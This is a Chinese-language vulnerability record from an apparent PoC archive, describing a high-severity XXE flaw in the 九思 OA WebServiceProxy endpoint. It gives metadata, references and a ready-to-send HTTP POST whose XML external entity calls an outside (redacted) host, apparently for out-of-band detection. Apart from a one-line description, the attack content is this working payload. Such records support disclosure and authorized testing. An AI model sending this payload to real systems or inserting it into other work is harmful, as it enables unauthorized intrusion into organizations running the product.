---
title: 九思OA WebServiceProxy XXE漏洞
cve: ''
severity: 高危
type: XXE
vendor: 九思
product: 九思OA
published: '2023-12-29 18:32:10'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/193d96ab-dfd2-4519-9432-c96ed3925882
biupoc_url: https://poc.biu.life/ti/9i_EdmuUDiERb24kNDpVJb7dtHuXnXT4xvqkKm-sU8BZwPcO47v7mWsrtZcG12luFuuXBrPwwq5sxk4
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3WebServiceProxy%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6705.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3WebServiceProxy%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://github.com/szjr123/JiusiOAExploitTool
- https://ddpoc.com/DVB-2024-7941.html
- https://cn-sec.com/archives/tag/%E4%B9%9D%E6%80%9Doa
---

# 九思OA WebServiceProxy XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9i_EdmuUDiERb24kNDpVJb7dtHuXnXT4xvqkKm-sU8BZwPcO47v7mWsrtZcG12luFuuXBrPwwq5sxk4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XXE
- **影响产品**：九思OA
- **收录日期**：2023-12-29 18:32:10
- **PoC 状态**：Public

## 描述

九思OA XXE漏洞

## PoC

```http
POST /jsoa/WebServiceProxy HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 139
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36

<?xml version="1.0" encoding="utf-8"?><!DOCTYPE aaa [<!ENTITY name SYSTEM "http://[REDACTED]/i/b2e5a7/xm0w/9kfw/" >]><name>&name;</name>
```

独立文件：[`pocs/2023/2023_九思oa-webserviceproxy-xxe漏洞.http`](../../pocs/2023/2023_九思oa-webserviceproxy-xxe漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/193d96ab-dfd2-4519-9432-c96ed3925882
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3WebServiceProxy%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6705.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3WebServiceProxy%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://github.com/szjr123/JiusiOAExploitTool
- https://ddpoc.com/DVB-2024-7941.html
- https://cn-sec.com/archives/tag/%E4%B9%9D%E6%80%9Doa
